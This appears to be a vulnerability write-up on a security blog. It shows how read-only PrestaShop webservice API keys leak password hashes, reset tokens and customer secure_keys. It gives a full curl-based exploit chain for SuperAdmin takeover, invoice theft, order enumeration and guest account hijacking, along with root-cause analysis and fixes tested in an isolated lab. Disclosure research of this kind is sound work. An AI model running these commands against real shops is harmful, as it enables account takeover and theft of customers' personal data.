---
title: "PrestaShop: SuperAdmin takeover via a read-only API key"
date: 2026-11-11 12:00:00 +0200
description: "PrestaShop publishes password hashes and live password reset tokens through its REST API. An integration key scoped to a single resource, with `GET` and nothing else, is enough to take over the SuperAdmin account. A second key, scoped the same way, reads every customer's permanent `secure_key` and turns it into unauthenticated invoice downloads and guest account takeover."
tags: [Security Research]
draft: false
lang: en
ref: prestashop_ro_api_key

---

# Introduction

I spend most of my time on the blue side, but every now and then I go digging through the source of some big open source project just to see how it holds up. This time it was PrestaShop, and what I found bothered me enough to write it up properly.

The short version: if a shop has the webservice enabled, an API key that was deliberately locked down to read-only on a single resource is enough to take over the SuperAdmin account. A second key, scoped just as tightly, lets anyone download other customers' invoices with no session at all and hijack guest accounts. Neither of these needs a misconfigured key. The keys are configured exactly the way a careful integrator *should* configure them. That's the part I find interesting, so let me walk you through it.

![One read-only API key to rule them all](/assets/img/prestashop_ro_api_key/meme-readonly-key.png)

# Summary

- [What PrestaShop is](#what-prestashop-is)
- [The root cause in one screen of code](#the-root-cause-in-one-screen-of-code)
- [Flaw 1: employees key to back office administrator](#flaw-1-employees-key-to-back-office-administrator)
- [Flaw 2: customers key to other people's documents and accounts](#flaw-2-customers-key-to-other-peoples-documents-and-accounts)
- [What this is not](#what-this-is-not)
- [The fix](#the-fix)
- [The lab](#the-lab)
- [Takeaway](#takeaway)

# What PrestaShop is

If you already know PrestaShop you can skip this, but I want everyone on the same page.

PrestaShop is an open source e-commerce platform written in PHP, and it powers somewhere around 300,000 shops. It's self hosted, so the merchant runs the code on their own box, and the project ships a module marketplace, a theme system and a back office for staff.

Two parts matter for this article.

**The back office:** a Symfony based admin panel. It lives in a directory whose name the merchant chooses at install time, something like `/admin123abc/`. Staff accounts are rows in `ps_employee`, each with a profile that grants permissions. Profile 1 is SuperAdmin, the one that can do everything.

**The legacy Webservice:** a REST API, disabled by default, that merchants turn on to connect an ERP, a CRM, a PIM or a mobile app. It exposes 64 resources like `products`, `orders`, `customers` and `employees`. Authentication is an API key sent as the HTTP Basic username. Authorization is a grid of grants: for each key, a list of `(resource, method)` pairs. You can limit a key to `GET` on `products` and nothing else.

And that grid is the *whole* permission model. There is no field level dimension to it. That, in one sentence, is the problem.

---

# The root cause in one screen of code

PrestaShop models are classes with a `$definition` array that lists every database column. The webservice builds the set of readable fields straight from that definition. Here's the relevant bit in `classes/ObjectModel.php`, inside `getWebserviceParameters()`:

```php
foreach ($this->def['fields'] as $field_name => $details) {
    if (!isset($resource_parameters['fields'][$field_name])) {
        $resource_parameters['fields'][$field_name] = [];
    }
    // every definition field becomes a webservice field
}
```

Every column gets promoted. There's no allowlist, and nothing is redacted by default.

There is exactly one way to suppress a field, and it's in `classes/webservice/WebserviceOutputBuilder.php:536`:

```php
if (isset($ws_params['hidden_fields']) && in_array($field_name, $ws_params['hidden_fields'])) {
    return '';
}
```

So field visibility is opt-out. If a class forgets to declare `hidden_fields`, it publishes everything it stores. Everything.

Now, `Customer` does carry `'setter' => false` on `secure_key` at `classes/Customer.php:146`, and you might think that protects it. It doesn't. That flag blocks *writes* only. `renderField()` honours it for output solely when `schemaToDisplay === 'blank'`, never on an actual data `GET`. So it reads out fine.

## Measured scope

I didn't want to eyeball this, so I wrote a harness that parses the real resource table and each class's real `$definition`, then runs the promotion loop above verbatim. Of the 64 registered resources, six carry secret bearing fields and declare no `hidden_fields`:

```
  carts              class=Cart           -> secure_key
  customer_threads   class=CustomerThread -> token
  customers          class=Customer       -> last_passwd_gen, secure_key, passwd,
                                             reset_password_token, reset_password_validity
  employees          class=Employee       -> last_passwd_gen, passwd,
                                             reset_password_token, reset_password_validity
  order_details      class=OrderDetail    -> download_hash
  orders             class=Order          -> secure_key

  control: resources that DO declare hidden_fields (3)
  categories       ["nleft","nright","groupBox"]
  order_details    ["tax_rate","tax_name"]
  stock_movements  ["referer","employee_firstname","employee_lastname"]
```

`order_details` is my favourite illustration of how this happens in practice. The author did use `hidden_fields` there, to hide two tax display columns, and in the very same declaration left `download_hash` exposed. `download_hash` is the capability token that `GetFileController` consumes. So the mechanism was right there in front of them, used for cosmetic columns, and the actual secret slipped through.

And here's the thing that really sells it: the project's own code disagrees with its own API. `src/Adapter/Customer/QueryHandler/SearchCustomersHandler.php:105` strips the exact same five fields, under a comment that literally reads *"Removing some information that could be considered a security risk"*. `classes/controller/FrontController.php:1704` strips `secure_key` and `passwd` from the front office presenter. So two components in the codebase treat these as secrets. A third publishes them to anyone with a read-only key.

---

# Flaw 1: employees key to back office administrator

## Prerequisites

| # | Prerequisite | How realistic |
|---|---|---|
| 1 | `PS_WEBSERVICE` enabled | Off by default. On in any shop with an ERP, CRM or mobile app integration. |
| 2 | An API key granted `(employees, GET)` and nothing else | This is the least privilege configuration. A careful integrator asks for exactly this. |
| 3 | The back office directory name | Not disclosed by the API. See the limits below. |

## The limits of those prerequisites

These prerequisites form two tiers. With 1 and 2 alone, a read-only key already discloses every employee's bcrypt hash, email and `id_profile` — bad on its own. Prerequisite 3 only unlocks the upper tier: the full SuperAdmin account takeover. So I'll take the prerequisites one at a time, starting with the one that caps the severity.

I want to be honest about prerequisite 3, because it's the one that caps the severity, and I'd rather call that out myself than have you catch it.

The back office directory is a filesystem directory name. `admin-dev/index.php:14` does `define('_PS_ADMIN_DIR_', __DIR__)`. I went looking for the installed value in `ps_configuration`, `ps_employee` and `ps_shop_url` and got nothing back. It's in no database column, which means no webservice resource can leak it. The official Docker image randomises it too; mine landed on `admin782iqhyjytstwb5k5yi`.

So you have to get it out of band. That's obscurity, not authentication, and I want to be clear about the distinction. It's never rotated, and it leaks into Referer headers, browser history, bookmarks, proxy logs, backups and support tickets. But it's still a real barrier, and that's exactly why I'm proposing `AC:H` and not screaming "critical".

Prerequisite 1 is a genuine limit too. A shop that never enabled the webservice simply isn't affected by either flaw. No webservice, no problem.

**But here's what matters: the flaw does not depend on prerequisite 3.** Take the directory out of the picture entirely and the full takeover goes away, sure. But a read-only integration key still discloses every employee's bcrypt hash, email address and profile id. That part needs prerequisites 1 and 2 only, and that alone is already bad.

## Why the token is enough

The reset endpoints are public by design, and that's not a bug on its own. A locked out employee has no session, so the reset form obviously can't require one.

`app/config/admin/security.yml:48`:

```yaml
- { route: 'admin_request_password_reset', roles: PUBLIC_ACCESS }
- { route: 'admin_reset_password',         roles: PUBLIC_ACCESS }
```

The handler then resolves the employee from the submitted token, and nothing else. `src/PrestaShopBundle/Security/Admin/EmployeePasswordResetter.php:72`:

```php
if ($employee->getResetPasswordToken() !== $resetPasswordToken) {
    throw new InvalidEmployeeResetPasswordTokenException();
}
// ...
$employee->setPassword($this->hashing->hash($newPassword, $this->cookieKey));
```

That's the entire credential check. The token is the key to the door. (It's also not a constant time comparison, which is its own small smell, but that's secondary once the token is being published anyway.)

So the token is a bearer credential for a password write. And `classes/Employee.php:123` declares `$webserviceParameters` with a `fields` key and no `hidden_fields`, while `:117` drops `reset_password_token` right into `$definition`. You can already see where this is going.

Neither of the two guards you might hope for actually gets in the way. `checkLastPasswordGeneration()` throttles on time since the last password *change*, not the last reset *request*. And no profile is excluded from reset, SuperAdmin included.

## Technical operations

Let's actually do it. Set the variables first.

```bash
SHOP="http://ps-shop"
ADMIN="admin782iqhyjytstwb5k5yi"
KEY_EMPLOYEES="<the employees-only key>"
KEY_CONTROL="<a countries-only key, for the negative control>"
```

**Step 0. Negative control.** Before anything else, prove the `employees` scope is actually required, otherwise the whole chain proves nothing.

```bash
curl -i -u "$KEY_CONTROL:" "$SHOP/api/employees?display=full"
```

Expected:

```
HTTP/1.1 401 Unauthorized
<error><code>26</code><message>Resource of type 'employees' is not allowed with this key</message></error>
```

![negative control](/assets/img/prestashop_ro_api_key/01-negative-control.png)

Good. A key without the `employees` grant can't touch it.

**Step 1. Read the staff table.**

```bash
curl -u "$KEY_EMPLOYEES:" "$SHOP/api/employees?display=full"
```

Expected, trimmed to the fields that matter:

```xml
<employee>
  <id><![CDATA[1]]></id>
  <id_profile><![CDATA[1]]></id_profile>
  <email><![CDATA[admin@lab.local]]></email>
  <passwd><![CDATA[$2y$12$1d7.A...]]></passwd>
  <reset_password_token><![CDATA[]]></reset_password_token>
  <reset_password_validity><![CDATA[]]></reset_password_validity>
  <last_passwd_gen><![CDATA[2026-11-06 23:41:02]]></last_passwd_gen>
</employee>
```

Three things are already done, right here, from one `GET`. The bcrypt hash is disclosed. The target picks itself, because `id_profile=1` is SuperAdmin, so I never had to guess who to go after. And the token field is present and empty, because no reset is pending yet.

![employees API response](/assets/img/prestashop_ro_api_key/02-employees-dump.png)
*The full employee record from a single `GET`: bcrypt `passwd` hash disclosed, `id_profile=1` (SuperAdmin), and `reset_password_token` present but empty.*

![baseline: reset token field empty](/assets/img/prestashop_ro_api_key/03-token-empty.png)
*Baseline for the before/after: `GET /api/employees/1` filtered to `reset_password_token` — empty, because no reset is pending yet.*

**Step 2. Trigger the reset yourself.** No API key here, no session, just the public form. It needs a CSRF token, so fetch the login page first and reuse its token and cookie jar.

```bash
curl -c jar -s "$SHOP/$ADMIN/login" -o login.html
TOKEN=$(grep -o 'name="request_password_reset\[_token\]" value="[^"]*"' login.html | cut -d'"' -f4)

curl -b jar -c jar -s -o /dev/null -w '%{http_code}\n' \
  -X POST "$SHOP/$ADMIN/request-password-reset" \
  --data-urlencode "request_password_reset[email_forgot]=admin@lab.local" \
  --data-urlencode "request_password_reset[_token]=$TOKEN" \
  --data-urlencode "request_password_reset[buttons][submit_login]="
```

Expected: `302`. The shop now has a live token sitting in the database, and it has helpfully mailed that token to the real administrator. The attacker never needs that email, though, which is the whole point of the next step.

![reset request accepted, HTTP 302](/assets/img/prestashop_ro_api_key/04-reset-trigger.png)
*Triggering the reset through the public form, no key and no session — HTTP 302, and the token is now live in the database.*

**Step 3. Read the live token through the read-only key.**

```bash
curl -u "$KEY_EMPLOYEES:" "$SHOP/api/employees/1"
```

Expected:

```xml
<reset_password_token><![CDATA[feca168a54cd1882600467d8f031963c7a38721f]]></reset_password_token>
<reset_password_validity><![CDATA[2026-11-07 00:24:29]]></reset_password_validity>
```

And there it is. This is the whole flaw in a single response. A `GET` only key just read a credential that authorises a password write on another principal. The field that was empty in step 1 now holds a live token I can use.

![live reset token read through a read-only key](/assets/img/prestashop_ro_api_key/05-token-read.png)

**Step 4. The reset form answers an anonymous requester.**

```bash
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  "$SHOP/$ADMIN/reset-password/feca168a54cd1882600467d8f031963c7a38721f"
```

Expected: `200 13863`. That's a password form, served with no session at all.

![reset form served anonymously](/assets/img/prestashop_ro_api_key/06-reset-form.png)
*The reset-password form rendered straight from the leaked token in a fresh browser — no login, no session.*

**Step 5. Set a password, then sign in.** Same CSRF dance as before, this time pulling the token from the reset page.

```bash
curl -c jar2 -s "$SHOP/$ADMIN/reset-password/$TOKEN" -o reset.html
RT=$(grep -o 'name="reset_password\[_token\]" value="[^"]*"' reset.html | cut -d'"' -f4)
```

![reset-password URL built from the leaked token](/assets/img/prestashop_ro_api_key/07-reset-url.png)

```bash
curl -b jar2 -c jar2 -s -o /dev/null -w '%{http_code}\n' \
  -X POST "$SHOP/$ADMIN/reset-password/$TOKEN" \
  -d "reset_password[new_password][first]=PwnedByAudit#2026" \
  -d "reset_password[new_password][second]=PwnedByAudit#2026" \
  -d "reset_password[_token]=$RT" \
  -d "reset_password[submit_login]="

curl -b jar2 -c jar2 -s -L -o bo.html -w '%{http_code} %{size_download}\n' \
  -X POST "$SHOP/$ADMIN/" \
  -d "email=admin@lab.local" -d "passwd=PwnedByAudit#2026" -d "submitLogin=1"

grep -c -E 'Dashboard|Catalog|Customers|Modules|Advanced Parameters' bo.html
```







Expected: `200` on the reset, then `200 158471` on the login, then `5` menu entries matched. That session is SuperAdmin.

![password changed successfully](/assets/img/prestashop_ro_api_key/08-reset-success.png)
*The reset form confirms the password was changed, still with no authentication involved.*

![back office dashboard](/assets/img/prestashop_ro_api_key/09-dashboard.png)
*The back office dashboard, logged in with the attacker-chosen password. Full left menu, including Modules and Advanced Parameters.*

From a SuperAdmin session, installing a module is a supported path to code execution on the host, so this doesn't stop at the admin panel. And the legitimate owner is now locked out of the account whose password just got rewritten.

Here's the full transcript of the chain, zero failed assertions:

```
[E8] NEGATIVE CONTROL ... PASS  refused with HTTP 401
[E1] PASS  password hash disclosed, e.g. $2y$12$1d7.A... (60 chars)
     PASS  target selected from API data alone: id=1 email=admin@lab.local (SuperAdmin)
[E3] PASS  reset requested with no authentication whatsoever
[E4] PASS  LIVE RESET TOKEN READ THROUGH A READ-ONLY API KEY (40 chars)
[E5] PASS  reset form served to an unauthenticated requester (PUBLIC_ACCESS confirmed)
[E7] PASS  BACK-OFFICE SESSION ESTABLISHED AS SUPERADMIN
=== RESULT: CHAIN CONFIRMED END TO END (0 failed assertion(s)) ===
```

---

# Flaw 2: customers key to other people's documents and accounts

## Prerequisites

| # | Prerequisite | How realistic |
|---|---|---|
| 1 | `PS_WEBSERVICE` enabled | Same as flaw 1. Off by default, on wherever an integration exists. |
| 2 | An API key granted `(customers, GET)` and nothing else | The normal grant for a CRM, a loyalty app or a newsletter sync. |

## The limits of those prerequisites

This one's nastier, because there's no third prerequisite. No admin directory, no out of band value, no victim interaction. Order selectors are just sequential integers you can count through.

There is one real limit on the write half, and I'll be straight about it. The guest conversion only works against accounts created by guest checkout. `Customer::customerExists()` defaults `$ignoreGuest = true`, which appends `AND is_guest = 0`, so a guest's own address never blocks the conversion. Registered accounts aren't writable this way.

A second limit I checked and deliberately did not overclaim. `controllers/front/GetFileController.php:184` validates `secure_key` on the unauthenticated arm, but execution carries on to `:214`, where a registered owner gets redirected. So downloadable product files are reachable for guest victims only. That bound comes from reading the source. My live test returned an unexpected response, so I'm reporting it as an open question rather than dressing it up as a confirmed result.

## Why `secure_key` is worse than it looks

`secure_key` is a 32 character MD5-shaped value, created once per customer. And "once" is doing a lot of work in that sentence.

`classes/Customer.php:241` assigns it inside `add()` only, and `:146` marks it `'setter' => false`. **It can never be rotated.** So one disclosure is permanent, for the entire lifetime of the account. There's no "change your key and you're safe" story here.

It gets better. `classes/PaymentModule.php:1101` copies the customer value onto every order:

```php
$order->secure_key = pSQL($context->customer->secure_key);
```

So the per-order key *is* the customer wide key. One leaked value matches every order that customer ever placed, past and future.

And then `controllers/front/PdfInvoiceController.php` turns it into a full replacement for a session. Look at how the two authorisation arms are wired, because they're mutually exclusive:

```php
// :51  with secure_key submitted
if (!hash_equals($order->secure_key, $securekey)) {
    // refuse
}
// :55  only reached when secure_key is ABSENT
elseif ($order->id_customer != $this->context->customer->id) {
    // refuse
}
```

Read that carefully. Ownership is only checked when the key is *missing*. Supply the key and the ownership check never runs.

`OrderConfirmationController` goes even further. It declares no `$auth`, so it inherits `FrontController::$auth = false`. The only gate in `init()` is `hash_equals()` on `key` at `:88`. Then `:98` binds `$this->customer` to the order's owner. And `postProcess()` happily accepts `submitTransformGuestToCustomer` and writes a password from the request body. There's even a comment at `:107` that spells out the assumption the whole thing rests on:

> *"There is no need to check other variables, because hacker would be kicked out in init(), if he tried to convert another customer"*

The problem with that reasoning: `init()`'s only check is the value the webservice publishes. So the thing that's supposed to kick the attacker out is the thing the attacker already has.

## Technical operations

```bash
SHOP="http://ps-shop"
KEY_CUSTOMERS="<the customers-only key>"
KEY_CONTROL="<a countries-only key>"
```

**Step 0. Negative control.**

```bash
curl -i -u "$KEY_CONTROL:" "$SHOP/api/customers?display=full"
```

Expected: `HTTP/1.1 401 Unauthorized`, error 26. Same as before, a key without the grant gets nothing.

**Step 1. Harvest every key in one request.** `setFieldsToDisplay()` accepts the requester's own `display` value, so `full` hands back the whole corpus in one shot.

```bash
curl -u "$KEY_CUSTOMERS:" "$SHOP/api/customers?display=full" -o customers.xml
grep -c '<customer' customers.xml
grep -o '<secure_key><!\[CDATA\[[a-f0-9]*' customers.xml | head -3
```

Expected:

```
HTTP 200, 18654 bytes
customers returned: 10
  id=3   registered921132@lab.local   secure_key=e675355631b98e4600b953fe770253de passwd=$2y$12$x8r...
  id=4   registered921149@lab.local   secure_key=32a7719872b599da8eb1003580b77b75 passwd=$2y$12$fyz...
PASS  secure_key disclosed for EVERY customer (10/10)
```

![customers API response](/assets/img/prestashop_ro_api_key/10-customers-dump.png)
*One request, every customer, each with their `secure_key` and `passwd`.*

**Step 2. Download another customer's invoice with no session.**

The URL form matters here, and it tripped me up on my first pass, so learn from my mistake. With `PS_REWRITING_SETTINGS=1`, `canonicalRedirection()` 302s an `index.php?controller=x` GET to the friendly URL and drops the extra query parameters along the way. Use the canonical form that `Link::getPageLink()` emits, or you'll get false negatives like I did.

```bash
curl -s -o inv.pdf -w '%{http_code} %{content_type} %{size_download}\n' \
  "$SHOP/?controller=pdf-invoice&id_order=8&secure_key=27292dcf3ce81235b6164bf87b49278b"
head -c 8 inv.pdf
```

Expected:

```
200 application/pdf 469505
%PDF-1.7
```

That PDF carries the victim's full billing and delivery address and their purchase history. No session was involved in getting it.

![cross-customer invoice](/assets/img/prestashop_ro_api_key/11-invoice.png)
*Another customer's invoice PDF, address block visible, pulled with no cookie sent.*

**Step 3. The controls that make it a vulnerability.** Same discipline as flaw 1, prove it's the key doing the work.

```bash
# wrong key
curl -s "$SHOP/?controller=pdf-invoice&id_order=8&secure_key=00000000000000000000000000000000"
# no key
curl -s -o /dev/null -w '%{http_code} %{redirect_url}\n' "$SHOP/?controller=pdf-invoice&id_order=8"
```

Expected:

```
The invoice was not found.
302 http://ps-shop/login?back=pdf-invoice
```

A wrong key is correctly refused, and a missing key hits the login gate. So the API-read key is precisely the thing that bypasses authentication, nothing else.

![invoice controls](/assets/img/prestashop_ro_api_key/12-invoice-controls.png)
*Both controls in one capture: a wrong key refused, a missing key redirected to login. This is what separates it from CVE-2024-34717.*

**Step 4. Enumeration oracle.** Replay one key across order ids.

```bash
for i in $(seq 1 8); do
  printf '%s ' "$i"
  curl -s -o /dev/null -w '%{content_type}\n' \
    "$SHOP/?controller=pdf-invoice&id_order=$i&secure_key=27292dcf3ce81235b6164bf87b49278b"
done
```

Expected: `application/pdf` for order 8, `text/html` for 1 to 7. That differential tells you exactly which orders belong to the key holder, which is a neat little oracle on top of everything else.

![enumeration oracle across order ids](/assets/img/prestashop_ro_api_key/13-oracle.png)
*Replaying one key across order ids: `application/pdf` only for the order the key owns, `text/html` for the rest.*

**Step 5. Write a password onto a guest account.**

```bash
curl -s -o /dev/null -w '%{http_code}\n' \
  "$SHOP/order-confirmation?id_cart=13&id_module=1&id_order=9&key=d049b075136ed84942137c16d5ce7971"

curl -s -o /dev/null -w '%{http_code}\n' \
  -X POST "$SHOP/order-confirmation?id_cart=13&id_module=1&id_order=9&key=d049b075136ed84942137c16d5ce7971" \
  -d "submitTransformGuestToCustomer=1" -d "password=PwnedByAudit#2026"

curl -c fjar -s -o /dev/null -X POST "$SHOP/login" \
  -d "email=guest921593@lab.local" -d "password=PwnedByAudit#2026" -d "submitLogin=1"
curl -b fjar -s -o /dev/null -w '%{http_code} %{url_effective}\n' -L "$SHOP/identity"
```

Expected: `200`, then `200`, then `200 http://ps-shop/identity`. A wrong key on the same page returns `404` to `/page-not-found`, so once again the key is the only thing granting access. `/identity` is customer only, so a `200` there proves I'm genuinely logged in as the victim.

---

# What this is not

I did my homework here, because the first question any maintainer is going to ask is "isn't this already fixed?" So let me head that off.

**It's not CVE-2024-34717.** That advisory covered downloading any invoice anonymously by supplying a *random* `secure_key`, and it was fixed in 8.1.6 by adding `hash_equals()`. That fix is present and working in 9.2.0, and my step 3 control proves it: a wrong key is refused. The 8.1.6 fix made the comparison correct. The remaining problem is that the compared secret is published by the API. For calibration, CVE-2024-34717 scored 5.3 for leaking a single invoice, and what I'm describing is strictly worse.

**It's not fixed by PR #42021.** That PR replaced `sha1(time() . $salt)` with `bin2hex(random_bytes(20))` for reset tokens, merged for 9.2.1. It makes the token unguessable, which is great, and completely moot when the API hands the token over on request. I checked `develop` on 2026-11-06: `random_bytes` is in there, and `hidden_fields` is still absent from `Customer` and `Employee`.

**It's not GitHub issue #19291.** That issue, "Improve Webservice Security", was closed "No change required", and it was about per-customer login and ownership scoping. Field visibility was never discussed. The strings `passwd`, `secure_key` and `reset_password_token` don't appear anywhere on that page. And flaw 1 isn't a case of "well, you can do whatever the key enables": the key is granted `GET` and walks away with a credential write on another principal plus an administrator session. That's not what the key was scoped to do.

---

# The fix

The immediate fix is one line per class. Genuinely, that's it for stopping the bleeding.

```php
// classes/Customer.php
'hidden_fields' => ['secure_key', 'passwd', 'last_passwd_gen',
                    'reset_password_token', 'reset_password_validity'],

// classes/Employee.php
'hidden_fields' => ['passwd', 'last_passwd_gen',
                    'reset_password_token', 'reset_password_validity'],

// classes/order/Order.php, classes/Cart.php            -> 'secure_key'
// classes/order/OrderDetail.php  (extend the existing) -> 'download_hash'
// classes/CustomerThread.php                           -> 'token'
```

Those are the same five fields `SearchCustomersHandler.php:105` already strips, so I'm not even proposing a new secret list. The codebase already agreed with me somewhere else.

But patching the six classes only closes the six holes I happened to find. The structural fixes are what stop the *seventh* one, whenever someone adds a new secret column two years from now.

1. Invert the default. Promote only fields a class explicitly publishes, so a new secret column is private until someone deliberately exposes it.
2. Add a CI assertion, in the spirit of the existing `SecurityAttributeLinterCommand`, that fails when a webservice-exposed `$definition` holds a secret-named field with no `hidden_fields` cover.
3. Store a hash of the reset token rather than the token itself.
4. Decouple `secure_key` from document authorisation. Issue a per-order, expiring, single-purpose capability, and make `PdfInvoiceController` check ownership *in addition to* the capability by removing the mutual exclusivity between its two arms.
5. Require authentication, or a separate single-use token, for `submitTransformGuestToCustomer`. Reading a confirmation page should never write a credential. Ever.
6. Use `hash_equals()` at `EmployeePasswordResetter.php:72`.

One last note on why this survived in the tree for so long. `tests/UI/campaigns/functional/WS/` contains CRUD cases for `countries`, `orders`, `products`, `stores` and `categories`. The two resources carrying credential material have no test case at all, so no test would ever notice a secret entering a response. And it's actually worse than a gap: `02_ordersCRUD.ts:733` reads `secure_key` out of the orders response and feeds it straight back into an update, so the current suite actively *depends* on the leak. A fix has to touch that test, which is its own little tell.

---

# The lab

Everything above ran against PrestaShop 9.2.0 and MariaDB 11 in containers, on a Docker network created with `--internal`. I'm a blue teamer by day, so I care about not fooling myself, and I wanted this airtight.

Installation needs a bridge network, because the installer downloads a language pack. So both containers got installed on a bridge, then moved onto the internal network, and the bridge was deleted. I didn't assume the loss of egress, I asserted it: from inside the lab, TCP to `1.1.1.1:443` was refused and `prestashop.com` didn't resolve. Nothing was published to the host. All attacker requests came from a third container inside that same network. No system other than that throwaway instance was ever touched.

I issued the keys in SQL rather than clicking through the UI, so the grants are exact and anyone can verify them:

```sql
INSERT INTO ps_webservice_permission (resource, method, id_webservice_account)
  VALUES ('employees','GET',@emp);
```

and read them back before testing:

```
description                              resource    method  active
audit-lab employees-read-only            employees   GET     1
audit-lab customers-read-only            customers   GET     1
audit-lab countries-read-only (control)  countries   GET     1
```

So the least privilege premise is measured, not asserted. The keys really do have one grant each.

And to be completely clear: every credential in this article is lab-only, generated for a throwaway instance. The hashes, keys, names and addresses all belong to fixture accounts. No real data is present anywhere in here.

---

# Takeaway

The thing I keep coming back to is this: the configuration that produces both flaws is the *recommended* one. A key scoped to the single resource an integration needs, with `GET` only. If you did everything right, you're still exposed. That's what makes it worth writing up.

The underlying pattern is worth naming, because it isn't specific to PrestaShop at all. When a serialization layer derives its output from the storage schema, every new column gets published by default, and your security now depends on every author remembering to opt out, forever. The invariant here was understood, I want to stress that. Three resources use `hidden_fields`, and two other components strip the same fields by hand. It was simply unenforced on the classes that mattered, because nothing *made* it enforced.

There's a related instance of the exact same shape sitting one directory over. `src/PrestaShopBundle/Routing/Linter/AdminRouteProvider.php:38` skips any route whose name doesn't begin with `admin_`, so the security linter is structurally blind to every module route. Same failure mode: an invariant enforced by convention, with no mechanism to catch an omission. Convention isn't enforcement, and that gap is where both of these flaws lived.

---

*This research was carried out with AI assistance: a language model helped me read the codebase, build the test harnesses and the lab tooling, and draft this write-up. But every claim here was verified against the PrestaShop source at the cited file and line, and both chains were demonstrated end to end on the lab instance, with negative controls proving that the stated cause is what grants access. Nothing here rests on a model's assertion alone.*
